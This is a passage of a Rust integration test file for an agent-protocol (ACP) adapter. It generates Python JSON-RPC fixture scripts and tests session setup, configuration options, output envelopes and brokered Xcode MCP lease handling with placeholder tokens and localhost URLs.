//! ACP adapter integration tests.
//!
//! Spawns Python fixtures speaking real ACP JSON-RPC 2.0 over ndjson stdio
//! (`initialize` → `session/new` → `session/prompt` → `session/close`) and verifies
//! transport, adapter, runtime-manager, brokered Xcode MCP, and P079 posture contracts.

#[cfg(unix)]
#[path = "support/xcode_bridge_pool.rs"]
mod bridge_pool;

#[path = "../test-support/request.rs"]
mod test_requests;

#[path = "../../domain/test-support/records.rs"]
mod test_records;

use acp::ExecutionRequest;

#[cfg(unix)]
use acp::adapters::{
    claude::ClaudeAgentAdapter, codex::CodexAdapter, AcpAdapter, LaunchResourceGuard,
    ProviderCapabilityCache,
};
#[cfg(unix)]
use acp::transport::{build_session_new_params, AcpSessionConfig, AcpTransportSession};
#[cfg(unix)]
use acp::{
    AcpCompletionCaptureSource, AcpMcpServerPayload, AcpPromptProgressKind, AcpPromptProgressSink,
    AcpPromptProgressUpdate, AcpRuntimeManager, BrokeredXcodeLeaseAttachment,
    BrokeredXcodeMcpIntent, ResolvedMcpServerTransport, XcodeBrokerLeaseAttacher, XcodeMcpBackend,
    XcodeMcpBackendRequestContext, XcodeMcpBridgePool, XcodeMcpBridgePoolConfig,
    XcodeMcpLeaseState,
};
#[cfg(unix)]
use domain::agent::AgentStatus;
#[cfg(unix)]
use domain::discovery::{
    AuthorizedRoot, ExpectedOutputSpec, ExpectedPathBaselineStatus, LegacyBroadDiscoveryPolicy,
    OutputRootClass,
};
#[cfg(unix)]
use domain::ids::{AgentExecutionId, RunId};
#[cfg(unix)]
use domain::xcode_runtime::{
    McpBrokerObservation, XcodeRuntimeFailureClass, XcodeRuntimeObservationUpdate,
};
#[cfg(unix)]
use serde_json::{json, Value};
#[cfg(unix)]
use std::collections::{BTreeMap, BTreeSet};
#[cfg(unix)]
use std::os::unix::fs::PermissionsExt;
#[cfg(unix)]
use std::path::{Path, PathBuf};
#[cfg(unix)]
use std::process::Stdio;
#[cfg(unix)]
use std::sync::Arc;
#[cfg(unix)]
use std::time::Duration;
#[cfg(unix)]
use tokio::process::{Child, Command};
#[cfg(unix)]
use tokio::sync::{mpsc, Mutex};
#[cfg(unix)]
use tokio::time::timeout;

#[cfg(unix)]
mod fixture {
    use super::*;

    const ACP_PREAMBLE: &str = include_str!("fixtures/protocol.py");

    pub fn write_script(script: PathBuf, code: impl AsRef<str>) -> String {
        std::fs::write(&script, code.as_ref()).unwrap();
        let mut permissions = std::fs::metadata(&script).unwrap().permissions();
        permissions.set_mode(0o755);
        std::fs::set_permissions(&script, permissions).unwrap();
        script.to_string_lossy().into_owned()
    }

    pub fn write_acp_script(tmpdir: &Path, name: &str, body: impl AsRef<str>) -> String {
        write_script(tmpdir.join(name), [ACP_PREAMBLE, body.as_ref()].concat())
    }

    pub fn create_success_script(tmpdir: &Path) -> String {
        write_acp_script(
            tmpdir,
            "acp_success.py",
            r#"import os
initialize(serverInfo={"name": "test-fixture", "version": "0.0.1"})
msg = require(); cwd = msg.get("params", {}).get("cwd", "/tmp"); session_id = "fixture-session-success"
reply(msg, {"sessionId": session_id})
msg = require()
try:
    open(os.path.join(cwd, "result.json"), "w").write('{"ok": true}\n')
except OSError as e:
    sys.stderr.write(f"fixture: could not write artifact: {e}\n")
send({"jsonrpc": "2.0", "method": "session/update", "params": {"update": {"sessionUpdate": "agent_message_chunk", "content": "Done."}}})
finish_prompt(msg, session_id); read_trailing_message(); sys.exit(0)
"#,
        )
    }

    pub fn create_delayed_prompt_progress_script(tmpdir: &Path) -> String {
        write_acp_script(
            tmpdir,
            "acp_delayed_prompt_progress.py",
            r#"import os, time
initialize(serverInfo={"name": "progress-fixture", "version": "0.0.1"})
msg = require(); cwd = msg.get("params", {}).get("cwd", "/tmp"); session_id = "fixture-session-delayed-progress"
reply(msg, {"sessionId": session_id})
msg = require()
send({"jsonrpc": "2.0", "method": "session/update", "params": {"update": {"sessionUpdate": "agent_message_chunk", "content": "working..."}}})
time.sleep(2.0)
open(os.path.join(cwd, "result.json"), "w").write('{"ok": true}\n')
finish_prompt(msg, session_id); read_trailing_message(); sys.exit(0)
"#,
        )
    }

    pub fn create_set_mode_script(tmpdir: &Path, observed_mode_path: &Path) -> String {
        let p = observed_mode_path.to_string_lossy();
        write_acp_script(
            tmpdir,
            "acp_set_mode.py",
            format!(
                r#"import pathlib
recv = recv_strict; initialize(); session_id = "fixture-session-set-mode"; open_session(session_id, "session/new")
msg = require("session/set_mode")
pathlib.Path({p:?}).write_text(msg.get("params", {{}}).get("modeId", ""))
reply(msg, {{}})
finish_prompt(require("session/prompt"), session_id); recv(); sys.exit(0)
"#
            ),
        )
    }

    pub fn create_reject_required_config_option_script(tmpdir: &Path) -> String {
        write_acp_script(
            tmpdir,
            "acp_reject_required_config.py",
            r#"initialize(serverInfo={"name": "required-config-fixture", "version": "0.0.1"})
open_session("fixture-session-required-config")
msg = require("session/set_config_option")
send({"jsonrpc": "2.0", "id": msg["id"], "error": {"code": -32000, "message": "model unavailable"}})
sys.exit(0)
"#,
        )
    }

    pub fn create_model_config_alias_script(tmpdir: &Path) -> String {
        write_acp_script(
            tmpdir,
            "acp_model_config_alias.py",
            r#"initialize(serverInfo={"name": "model-config-fixture", "version": "0.0.1"})
msg = require()
reply(msg, {"sessionId": "fixture-session-model-config", "configOptions": [{"id": "model", "name": "Model", "options": [
    {"value": "default", "name": "Default (recommended)", "description": "Opus 4.7 with 1M context - Most capable for complex work"},
    {"value": "sonnet", "name": "Sonnet", "description": "Sonnet 4.6 - Best for everyday tasks"},
    {"value": "haiku", "name": "Haiku", "description": "Haiku 4.5 - Fastest for quick answers"}
]}]})
msg = require("session/set_config_option"); params = msg.get("params", {})
if params.get("configId") != "model" or params.get("value") != "default":
    send({"jsonrpc": "2.0", "id": msg["id"], "error": {"code": -32000, "message": "unexpected config value", "data": params}})
else:
    reply(msg, {})
sys.exit(0)
"#,
        )
    }

    pub fn create_exact_best_effort_config_script(
        tmpdir: &Path,
        observed_path: &Path,
        rejection_code: Option<i64>,
    ) -> String {
        let name = if rejection_code.is_some() {
            "acp_exact_config_rejected.py"
        } else {
            "acp_exact_config_applied.py"
        };
        let p = observed_path.to_string_lossy();
        let rc = rejection_code.map_or_else(|| "None".to_string(), |c| c.to_string());
        write_acp_script(
            tmpdir,
            name,
            format!(
                r#"import pathlib
initialize()
msg = require("session/new"); model = msg.get("params", {{}}).get("model"); session_id = "fixture-session-exact-config"
reply(msg, {{"sessionId": session_id, "configOptions": [{{"id": "reasoning_effort", "name": "Reasoning effort", "options": [
    {{"value": "provider-substitute", "name": "max", "description": "conflicting max spelling"}},
    {{"value": "other", "name": "Maximum", "description": "contains max"}}
]}}]}})
msg = require("session/set_config_option"); params = msg.get("params", {{}})
pathlib.Path({p:?}).write_text(json.dumps({{"model": model, "config": params}}))
if {rc} is not None:
    send({{"jsonrpc": "2.0", "id": msg["id"], "error": {{"code": {rc}, "message": "effort unsupported"}}}})
else:
    reply(msg, {{}})
finish_prompt(require("session/prompt"), session_id); recv(); sys.exit(0)
"#
            ),
        )
    }

    pub fn create_config_wire_recorder_script(tmpdir: &Path, observed_path: &Path) -> String {
        let p = observed_path.to_string_lossy();
        write_acp_script(
            tmpdir,
            "acp_config_wire_recorder.py",
            format!(
                r#"import pathlib
initialize()
msg = require("session/new"); model = msg.get("params", {{}}).get("model"); session_id = "fixture-session-config-wire-recorder"
reply(msg, {{"sessionId": session_id}})
configs, prompt_count = [], 0
while True:
    msg = require(); method = msg.get("method")
    if method == "session/set_config_option":
        configs.append(msg.get("params", {{}})); reply(msg, {{}})
    elif method == "session/prompt":
        prompt_count += 1
        pathlib.Path({p:?}).write_text(json.dumps({{"model": model, "configs": configs, "prompt_count": prompt_count}}))
        finish_prompt(msg, session_id); recv(); sys.exit(0)
    else:
        sys.exit(1)
"#
            ),
        )
    }

    pub fn create_fail_script(tmpdir: &Path) -> String {
        write_acp_script(
            tmpdir,
            "acp_fail.py",
            r#"initialize(mcpCapabilities={"http": True})
open_session("fixture-session-fail")
msg = require()
send({"jsonrpc": "2.0", "id": msg["id"], "error": {"code": -32000, "message": "Agent execution failed (fixture)"}})
sys.exit(0)
"#,
        )
    }

    pub fn create_prompt_stdout_close_script(tmpdir: &Path, marker_path: &Path) -> String {
        let marker = marker_path.to_string_lossy();
        write_acp_script(
            tmpdir,
            "acp_prompt_stdout_close.py",
            format!(
                r#"import os
initialize(); open_session("fixture-stdout-close"); require()
os.close(sys.stdout.fileno())
close_msg = recv()
if close_msg and close_msg.get("method") == "session/close":
    open({marker:?}, "w").write("closed\n")
"#
            ),
        )
    }

    pub fn create_close_during_prompt_script(
        tmpdir: &Path,
        prompt_marker: &Path,
        close_marker: &Path,
    ) -> String {
        let (pm, cm) = (prompt_marker.to_string_lossy(), close_marker.to_string_lossy());
        write_acp_script(
            tmpdir,
            "acp_close_during_prompt.py",
            format!(
                r#"initialize(); open_session("fixture-close-during-prompt"); require()
open({pm:?}, "w").write("prompt-started\n")
while True:
    close_msg = recv()
    if close_msg is None: break
    if close_msg.get("method") == "session/close":
        open({cm:?}, "w").write("close-seen\n"); break
sys.exit(0)
"#
            ),
        )
    }

    pub fn create_parent_exit_with_stdout_holder_script(
        tmpdir: &Path,
        name: &str,
        holder_pid_path: &Path,
        after_handshake: bool,
    ) -> String {
        let hp = holder_pid_path.to_string_lossy();
        let handshake = if after_handshake {
            "initialize(); open_session(\"fixture-parent-exit\"); require()"
        } else {
            "require()"
        };
        write_acp_script(
            tmpdir,
            name,
            format!(
                r#"import os, time
{handshake}
if os.fork() == 0:
    open({hp:?}, "w").write(str(os.getpid())); time.sleep(30); os._exit(0)
os._exit(42)
"#
            ),
        )
    }

    pub fn create_overwrite_script(tmpdir: &Path) -> String {
        write_acp_script(
            tmpdir,
            "acp_overwrite.py",
            r#"import os
initialize()
msg = require(); cwd = msg.get("params", {}).get("cwd", "/tmp"); session_id = "fixture-session-overwrite"
reply(msg, {"sessionId": session_id})
msg = require(); open(os.path.join(cwd, "canonical.json"), "w").write('{"overwritten": true}\n')
finish_prompt(msg, session_id); sys.exit(0)
"#,
        )
    }

    pub fn create_noop_prompt_script(tmpdir: &Path) -> String {
        write_acp_script(
            tmpdir,
            "acp_noop_prompt.py",
            r#"initialize(); session_id = "fixture-session-noop"; open_session(session_id)
finish_prompt(require(), session_id); sys.exit(0)
"#,
        )
    }

    pub fn create_initialize_artifact_script(tmpdir: &Path, init_artifact: &Path) -> String {
        let p = init_artifact.to_string_lossy();
        write_acp_script(
            tmpdir,
            "acp_initialize_artifact.py",
            format!(
                r#"import os
msg = require(); open({p:?}, "w").write('{{"phase": "initialize"}}\n'); reply(msg, {{"protocolVersion": 1}})
msg = require(); cwd = msg.get("params", {{}}).get("cwd", "/tmp"); session_id = "fixture-session-initialize-artifact"
reply(msg, {{"sessionId": session_id}})
msg = require(); open(os.path.join(cwd, "prompt_created.json"), "w").write('{{"phase": "prompt"}}\n')
finish_prompt(msg, session_id); sys.exit(0)
"#
            ),
        )
    }

    pub fn create_envelope_only_script(tmpdir: &Path) -> String {
        write_acp_script(
            tmpdir,
            "acp_envelope_only.py",
            r#"initialize(); session_id = "fixture-session-envelope"; open_session(session_id); msg = require()
send({"jsonrpc": "2.0", "method": "session/update", "params": {"update": {"sessionUpdate": "agent_message_chunk", "message": {"content": [{"type": "text", "text": "<<<CHAINWORKS_OUTPUT:proposal_review>>>{\"status\":\"green\"}<<<END_CHAINWORKS_OUTPUT>>>"}]}}}})
finish_prompt(msg, session_id); sys.exit(0)
"#,
        )
    }

    pub fn create_terminal_output_envelope_script(tmpdir: &Path) -> String {
        write_acp_script(
            tmpdir,
            "acp_terminal_output_envelope.py",
            r#"initialize(); session_id = "fixture-session-terminal-output-envelope"; open_session(session_id); msg = require()
reply(msg, {"stopReason": "end_turn", "sessionId": session_id, "output": [{"type": "text", "text": "<<<CHAINWORKS_OUTPUT:proposal_review>>>{\"status\":\"green\"}<<<END_CHAINWORKS_OUTPUT>>>"}]})
sys.exit(0)
"#,
        )
    }

    pub fn create_p084_like_stringified_terminal_output_script(tmpdir: &Path) -> String {
        write_acp_script(
            tmpdir,
            "acp_p084_like_stringified_terminal_output.py",
            r#"initialize(); session_id = "fixture-session-p084-like-stringified-output"; open_session(session_id); msg = require()
payload = {"CHAINWORKS_OUTPUT": {
    "implementation_progress": {"status": "in_progress", "summary": "P084 retry reached output materialization", "completed_tasks": [], "remaining_tasks": ["finish rollout readback"]},
    "implementation_self_assessment": {"status": "needs_code_fixes", "seemingly_complete": False, "remaining_code_tasks": [], "handoff_tasks": [], "known_risks": [], "tests_run": [], "docs_impacted": [], "verification_green": True},
    "tests_result": {"status": "passed", "commands": ["./scripts/test-gate.sh proposal-084"], "failures": []}
}}
reply(msg, {"stopReason": "end_turn", "sessionId": session_id, "output": [{"type": "text", "text": json.dumps(json.dumps(payload, separators=(",", ":")))}]})
sys.exit(0)
"#,
        )
    }

    pub fn create_json_object_envelope_script(tmpdir: &Path) -> String {
        write_acp_script(
            tmpdir,
            "acp_json_object_envelope.py",
            r#"initialize(); session_id = "fixture-session-json-envelope"; open_session(session_id); msg = require()
payload = {"CHAINWORKS_OUTPUT": {"proposal_review": {"status": "green"}, "/tmp/run/implementation/progress.md": {"seemingly_complete": True}}}
send({"jsonrpc": "2.0", "method": "session/update", "params": {"update": {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": json.dumps(payload)}}}})
finish_prompt(msg, session_id); sys.exit(0)
"#,
        )
    }

    pub fn create_codex_task_complete_without_terminal_script(tmpdir: &Path) -> String {
        write_acp_script(
            tmpdir,
            "acp_codex_task_complete_without_terminal.py",
            r#"import os
from pathlib import Path
initialize()
msg = require(); cwd = msg.get("params", {}).get("cwd", "/tmp"); reply(msg, {"sessionId": "codex-fixture-session-store-terminal"})
require()
payload = {"CHAINWORKS_OUTPUT": {os.path.join(cwd, "audit", "proposal-vs-implementation.json"): {"status": "needs_code_fixes", "matches_proposal": False, "missing_items": []}}}
session_path = Path(os.environ["CODEX_HOME"]) / "sessions" / "2026" / "05" / "31" / "rollout.jsonl"
session_path.parent.mkdir(parents=True, exist_ok=True)
session_path.write_text(json.dumps({"timestamp": "2026-05-31T08:30:25.238Z", "type": "event_msg", "payload": {"type": "task_complete", "turn_id": "turn-1", "last_agent_message": json.dumps(payload, separators=(",", ":"))}}) + "\n")
sys.exit(0)
"#,
        )
    }

    pub fn create_codex_credits_exhausted_prompt_error_script(tmpdir: &Path) -> String {
        write_acp_script(
            tmpdir,
            "acp_codex_credits_exhausted_prompt_error.py",
            r#"import os
from pathlib import Path
initialize(); session_id = "codex-fixture-credits-exhausted"; open_session(session_id); msg = require()
session_path = Path(os.environ["CODEX_HOME"]) / "sessions" / "2026" / "06" / "15" / f"{session_id}.jsonl"
session_path.parent.mkdir(parents=True, exist_ok=True)
session_path.write_text(json.dumps({"timestamp": "2026-06-15T08:00:00.000Z", "type": "event_msg", "payload": {"type": "token_count", "rate_limits": {"credits": {"has_credits": False, "balance": 0, "unlimited": False, "limit_id": "codex-free-tier"}}}}) + "\n")
send({"jsonrpc": "2.0", "id": msg["id"], "error": {"code": -32603, "message": "Internal error"}})
sys.exit(0)
"#,
        )
    }

    pub fn create_reuse_script(tmpdir: &Path) -> String {
        write_acp_script(
            tmpdir,
            "acp_reuse.py",
            r#"import os
initialize()
msg = require(); cwd = msg.get("params", {}).get("cwd", "/tmp"); session_id = "fixture-session-reuse"
reply(msg, {"sessionId": session_id})
for turn, name in enumerate(("first.json", "second.json"), 1):
    msg = require(); open(os.path.join(cwd, name), "w").write(f'{{"turn": {turn}}}\n'); finish_prompt(msg, session_id)
require("session/close"); sys.exit(0)
"#,
        )
    }

    pub fn create_exits_after_first_prompt_script(tmpdir: &Path) -> String {
        write_acp_script(
            tmpdir,
            "acp_exits_after_first_prompt.py",
            r#"import os
initialize()
msg = require(); cwd = msg.get("params", {}).get("cwd", "/tmp"); session_id = "fixture-session-exits-after-first-prompt"
reply(msg, {"sessionId": session_id})
msg = require(); open(os.path.join(cwd, "first.json"), "w").write('{"turn": 1}\n'); finish_prompt(msg, session_id); sys.exit(0)
"#,
        )
    }

    pub fn create_usage_script(tmpdir: &Path) -> String {
        write_acp_script(
            tmpdir,
            "acp_usage.py",
            r#"initialize(); session_id = "fixture-session-usage"; open_session(session_id); msg = require()
send({"jsonrpc": "2.0", "method": "session/update", "params": {"update": {"kind": "usage", "usage": {"cost_cents": 42, "input_tokens": 60000, "cached_input_tokens": 6000, "output_tokens": 1200, "model_context_window": 200000}}}})
finish_prompt(msg, session_id); sys.exit(0)
"#,
        )
    }

    pub fn create_capability_probe_script(tmpdir: &Path, http_mcp: bool) -> String {
        let (script_name, marker_name, flag) = if http_mcp {
            ("acp_probe_http.py", "probe-http-count.txt", "True")
        } else {
            ("acp_probe_stdio.py", "probe-stdio-count.txt", "False")
        };
        let marker = tmpdir.join(marker_name);
        let mp = marker.to_string_lossy();
        write_acp_script(
            tmpdir,
            script_name,
            format!(
                r#"import pathlib
msg = require()
with pathlib.Path({mp:?}).open("a") as f: f.write("initialize\n")
reply(msg, {{"protocolVersion": 1, "serverInfo": {{"name": "probe-fixture", "version": "0.0.1"}}, "mcpCapabilities": {{"http": {flag}}}}})
for _ in sys.stdin: pass
sys.exit(0)
"#
            ),
        )
    }

    pub fn create_broker_attach_session_script(
        tmpdir: &Path,
        capture_path: &Path,
        warmup_marker_path: Option<&Path>,
    ) -> String {
        let cp = capture_path.to_string_lossy();
        let (name, sid, warmup_guard) = match warmup_marker_path {
            Some(wm) => (
                "acp_broker_attach_requires_warmup.py",
                "fixture-session-broker-attach-warmup",
                format!(
                    r#"if not pathlib.Path({:?}).exists():
    send({{"jsonrpc": "2.0", "id": msg["id"], "error": {{"code": -32000, "message": "warmup marker missing before session/new"}}}}); sys.exit(2)"#,
                    wm.to_string_lossy()
                ),
            ),
            None => ("acp_broker_attach.py", "fixture-session-broker-attach", String::new()),
        };
        write_acp_script(
            tmpdir,
            name,
            format!(
                r#"import pathlib
recv = recv_strict
initialize(serverInfo={{"name": "broker-attach-fixture", "version": "0.0.1"}}, mcpCapabilities={{"http": True}})
msg = recv()
if msg is None: sys.exit(0)
{warmup_guard}
pathlib.Path({cp:?}).write_text(json.dumps(msg.get("params", {{}})))
reply(msg, {{"sessionId": {sid:?}}})
finish_prompt(require(), {sid:?}); read_trailing_message(); sys.exit(0)
"#
            ),
        )
    }

    pub fn create_broker_attach_blocking_close_script(
        tmpdir: &Path,
        close_seen_path: &Path,
        allow_close_path: &Path,
    ) -> String {
        let (cs, ac) = (close_seen_path.to_string_lossy(), allow_close_path.to_string_lossy());
        write_acp_script(
            tmpdir,
            "acp_broker_attach_blocking_close.py",
            format!(
                r#"import pathlib, time
recv = recv_strict
initialize(serverInfo={{"name": "broker-attach-blocking-close", "version": "0.0.1"}}, mcpCapabilities={{"http": True}})
msg = require(); session_id = "fixture-session-" + str(msg["id"]); reply(msg, {{"sessionId": session_id}})
finish_prompt(require(), session_id)
msg = recv()
if msg is not None and msg.get("method") == "session/close":
    with pathlib.Path({cs:?}).open("a") as f: f.write(session_id + "\n")
    while not pathlib.Path({ac:?}).exists(): time.sleep(0.02)
sys.exit(0)
"#
            ),
        )
    }
}

#[cfg(unix)]
fn canonical_tempdir_path(tmp: &tempfile::TempDir) -> String {
    tmp.path()
        .canonicalize()
        .unwrap_or_else(|_| tmp.path().to_path_buf())
        .to_string_lossy()
        .into_owned()
}

#[cfg(unix)]
fn spawn_piped(script: &str) -> Child {
    Command::new(script)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap()
}

#[cfg(unix)]
fn adapter_test_request(tmp: &tempfile::TempDir, provider: &str) -> ExecutionRequest {
    ExecutionRequest {
        run_id: RunId::new(),
        stage_id: "stage_test".into(),
        attempt_number: 1,
        agent_id: "test-agent".into(),
        provider: provider.into(),
        workspace_root: tmp.path().to_string_lossy().into_owned(),
        prompt: "test prompt".into(),
        legacy_broad_discovery_policy: LegacyBroadDiscoveryPolicy::Disabled,
        owner_kind: "stage_execution".to_string(),
        ..crate::test_requests::execution_request()
    }
}

#[cfg(unix)]
fn brokered_xcode_request(tmp: &tempfile::TempDir, provider: &str) -> ExecutionRequest {
    ExecutionRequest {
        stage_id: "stage_xcode".into(),
        agent_id: "xcode-agent".into(),
        workspace_root: canonical_tempdir_path(tmp),
        prompt: "use xcode".into(),
        mcp_servers: vec![AcpMcpServerPayload {
            id: "xcode-broker".into(),
            extension_id: "xcode".into(),
            transport: ResolvedMcpServerTransport::XcodeBrokerIntent {
                intent: BrokeredXcodeMcpIntent {
                    extension_id: "xcode".into(),
                    runtime_id: "xcode-broker".into(),
                    server_id: "xcode".into(),
                    workspace_root: None,
                    xcode_pid_selector: None,
                    runtime_profile_id: Some("profile-xcode".into()),
                    permission_profile_id: None,
                    resolved_tool_allowlist_hash: None,
                    provider_http_required: true,
                },
            },
        }],
        ..adapter_test_request(tmp, provider)
    }
}

#[cfg(unix)]
fn brokered_xcode_request_with_exec(tmp: &tempfile::TempDir) -> ExecutionRequest {
    let mut req = brokered_xcode_request(tmp, "claude");
    req.agent_execution_id = Some(AgentExecutionId::new());
    req
}

#[cfg(unix)]
fn codex_variant_request(tmp: &tempfile::TempDir) -> ExecutionRequest {
    let mut request = brokered_xcode_request(tmp, "codex");
    request.stage_id = "stage_codex_variant".into();
    request.agent_id = "codex-variant-agent".into();
    request.model = Some("gpt-5.6-sol".into());
    request.effort = Some("max".into());
    request.prompt = "prove exact effort".into();
    request.mcp_servers.clear();
    request
}

#[cfg(unix)]
fn expect_broker_obs(update: &XcodeRuntimeObservationUpdate) -> &McpBrokerObservation {
    match update {
        XcodeRuntimeObservationUpdate::McpBrokerObservation(obs) => obs,
        other => panic!("unexpected update: {other:?}"),
    }
}

#[cfg(unix)]
fn broker_obs_by_disposition<'a>(
    updates: &'a [XcodeRuntimeObservationUpdate],
    disposition: &str,
) -> Vec<&'a McpBrokerObservation> {
    updates
        .iter()
        .filter_map(|u| match u {
            XcodeRuntimeObservationUpdate::McpBrokerObservation(obs)
                if obs.backend_start_disposition == disposition =>
            {
                Some(obs)
            }
            _ => None,
        })
        .collect()
}

#[cfg(unix)]
struct TestMcpBackend {
    tools_list_delay: Option<Duration>,
    fail_tools_list: bool,
    result: Value,
    pid: Option<i64>,
}

#[cfg(unix)]
#[async_trait::async_trait]
impl XcodeMcpBackend for TestMcpBackend {
    async fn forward_json_rpc(
        &self,
        _context: XcodeMcpBackendRequestContext,
        request: Value,
    ) -> anyhow::Result<Value> {
        if request.get("method").and_then(Value::as_str) == Some("tools/list") {
            if let Some(delay) = self.tools_list_delay {
                tokio::time::sleep(delay).await;
            }
            if self.fail_tools_list {
                anyhow::bail!("xcode_mcp_backend_crashed: fixture backend stopped");
            }
        }
        Ok(json!({
            "jsonrpc": "2.0",
            "id": request.get("id").cloned().unwrap_or(Value::Null),
            "result": self.result.clone()
        }))
    }

    async fn backend_process_id(&self, _lease_id: &str) -> Option<i64> {
        self.pid
    }
}

#[cfg(unix)]
struct FixtureLeaseAttacher {
    static_lease_id: Option<&'static str>,
    token_override: Option<&'static str>,
    warmup_marker: Option<PathBuf>,
    released: Option<Arc<Mutex<Vec<String>>>>,
}

#[cfg(unix)]
#[async_trait::async_trait]
impl XcodeBrokerLeaseAttacher for FixtureLeaseAttacher {
    async fn attach_brokered_xcode_leases(
        &self,
        req: &ExecutionRequest,
    ) -> anyhow::Result<BrokeredXcodeLeaseAttachment> {
        let gen = req.session_generation_id.as_deref().unwrap_or("missing-generation");
        let lease_id = self
            .static_lease_id
            .map(str::to_string)
            .unwrap_or_else(|| format!("lease-{gen}"));
        let token = self
            .token_override
            .map(str::to_string)
            .unwrap_or_else(|| format!("Bearer token-{gen}"));
        let mut attached = req.clone();
        let mut lease_ids = Vec::new();
        for server in &mut attached.mcp_servers {
            if let ResolvedMcpServerTransport::XcodeBrokerIntent { intent } = &server.transport {
                lease_ids.push(lease_id.clone());
                let headers = BTreeMap::from([("Authorization".to_string(), token.clone())]);
                *server = AcpMcpServerPayload {
                    id: intent.runtime_id.clone(),
                    extension_id: intent.extension_id.clone(),
                    transport: ResolvedMcpServerTransport::Http {
                        url: format!("http://127.0.0.1:8123/xcode-mcp/{lease_id}"),
                        headers,
                    },
                };
            }
        }
        Ok(BrokeredXcodeLeaseAttachment { request: attached, lease_ids })
    }

    async fn warm_up_brokered_xcode_leases(&self, lease_ids: &[String]) -> anyhow::Result<()> {
        if let Some(marker) = &self.warmup_marker {
            std::fs::write(marker, lease_ids.join("\n"))?;
        }
        Ok(())
    }

    async fn release_brokered_xcode_leases(&self, lease_ids: &[String]) -> anyhow::Result<()> {
        if let Some(released) = &self.released {
            released.lock().await.extend_from_slice(lease_ids);
        }
        Ok(())
    }
}

#[cfg(unix)]
#[tokio::test]
async fn test_claude_adapter_executes_subprocess_and_returns_artifacts() {
    let tmp = tempfile::tempdir().unwrap();
    let adapter = ClaudeAgentAdapter::new_with_binary(fixture::create_success_script(tmp.path()));
    let req = ExecutionRequest {
        workspace_root: canonical_tempdir_path(&tmp),
        legacy_broad_discovery_policy: LegacyBroadDiscoveryPolicy::WorkflowOptIn,
        ..adapter_test_request(&tmp, "claude")
    };
    let result = adapter.execute(req).await.unwrap();
    assert!(result.runtime_tool_path_preflight_json.is_none());
    assert_eq!(result.status, AgentStatus::Completed);
    assert_eq!(result.artifact_paths.len(), 1);
    let pre_init = result.acp_pre_initialize_local_latency_ms.expect("P053 pre-init latency");
    println!("observed acp_pre_initialize_local_latency_ms={pre_init}");
    assert!(result.artifact_paths[0].ends_with("result.json"));
}

#[cfg(unix)]
#[tokio::test]
async fn test_claude_adapter_legacy_broad_discovery_ignores_preexisting_files_on_first_prompt() {
    let tmp = tempfile::tempdir().unwrap();
    std::fs::write(tmp.path().join("stale.json"), "{\"stale\": true}\n").unwrap();
    std::thread::sleep(Duration::from_millis(1200));
    let adapter = ClaudeAgentAdapter::new_with_binary(fixture::create_success_script(tmp.path()));
    let req = ExecutionRequest {
        stage_id: "stage_legacy_post_prompt_only".into(),
        workspace_root: canonical_tempdir_path(&tmp),
        legacy_broad_discovery_policy: LegacyBroadDiscoveryPolicy::WorkflowOptIn,
        ..adapter_test_request(&tmp, "claude")
    };
    let result = adapter.execute(req).await.unwrap();
    assert_eq!(result.status, AgentStatus::Completed);
    assert_eq!(result.artifact_paths.len(), 1);
    assert!(result.artifact_paths[0].ends_with("result.json"));
}

#[cfg(unix)]
#[tokio::test]
async fn test_claude_adapter_keeps_legacy_broad_discovery_disabled_by_default() {
    let tmp = tempfile::tempdir().unwrap();
    let adapter = ClaudeAgentAdapter::new_with_binary(fixture::create_success_script(tmp.path()));
    let req = ExecutionRequest {
        stage_id: "stage_default_no_broad".into(),
        workspace_root: canonical_tempdir_path(&tmp),
        ..adapter_test_request(&tmp, "claude")
    };
    let result = adapter.execute(req).await.unwrap();
    assert_eq!(result.status, AgentStatus::Completed);
    assert!(result.artifact_paths.is_empty());
}

#[cfg(unix)]
#[tokio::test]
#[ignore = "manual P053 reference-workspace latency spot-check; set CHAINWORKS_P053_REFERENCE_WORKSPACE_ROOT"]
async fn p053_manual_reference_workspace_pre_initialize_latency() {
    let workspace_root = std::env::var("CHAINWORKS_P053_REFERENCE_WORKSPACE_ROOT")
        .expect("set CHAINWORKS_P053_REFERENCE_WORKSPACE_ROOT to the reference workspace root");
    assert!(Path::new(&workspace_root).is_dir());
    let tmp = tempfile::tempdir().unwrap();
    let adapter = ClaudeAgentAdapter::new_with_binary(fixture::create_noop_prompt_script(tmp.path()));
    let req = ExecutionRequest {
        stage_id: "p053_manual_reference_workspace".into(),
        workspace_root: workspace_root.clone(),
        prompt: "P053 manual reference workspace latency spot-check".into(),
        ..adapter_test_request(&tmp, "claude")
    };
    let result = adapter.execute(req).await.unwrap();
    assert_eq!(result.status, AgentStatus::Completed);
    assert!(result.artifact_paths.is_empty());
    let ms = result.acp_pre_initialize_local_latency_ms.expect("pre-init latency");
    println!("p053_manual_reference_workspace={workspace_root} acp_pre_initialize_local_latency_ms={ms}");
    assert!(ms < 1000);
}

#[cfg(unix)]
#[tokio::test]
async fn mcp_servers_session_new_serialization_tests() {
    let tmp = tempfile::tempdir().unwrap();
    let req = ExecutionRequest {
        mcp_servers: vec![AcpMcpServerPayload {
            id: "fs-runtime".into(),
            extension_id: "filesystem".into(),
            transport: ResolvedMcpServerTransport::Stdio {
                command: "mcp-filesystem".into(),
                args: vec!["--root".into(), "/tmp".into()],
                env: [("MCP_TOKEN".to_string(), "secret".to_string())].into_iter().collect(),
            },
        }],
        legacy_broad_discovery_policy: LegacyBroadDiscoveryPolicy::WorkflowOptIn,
        ..adapter_test_request(&tmp, "claude")
    };
    let captured = build_session_new_params(&req, &AcpSessionConfig::default()).unwrap();
    let s = &captured["mcpServers"][0];
    assert_eq!((&s["name"], &s["command"], &s["args"][0], &s["type"]), (&json!("fs-runtime"), &json!("mcp-filesystem"), &json!("--root"), &json!("stdio")));
    assert_eq!((&s["env"][0]["name"], &s["env"][0]["value"]), (&json!("MCP_TOKEN"), &json!("secret")));
    assert!(s.get("id").is_none() && s.get("extensionId").is_none() && s.get("transport").is_none());
}

#[cfg(unix)]
#[tokio::test]
async fn http_mcp_servers_session_new_serialization_tests() {
    let tmp = tempfile::tempdir().unwrap();
    let req = ExecutionRequest {
        mcp_servers: vec![AcpMcpServerPayload {
            id: "xcode-broker".into(),
            extension_id: "xcode".into(),
            transport: ResolvedMcpServerTransport::Http {
                url: "http://127.0.0.1:8123/xcode-mcp/lease-1".into(),
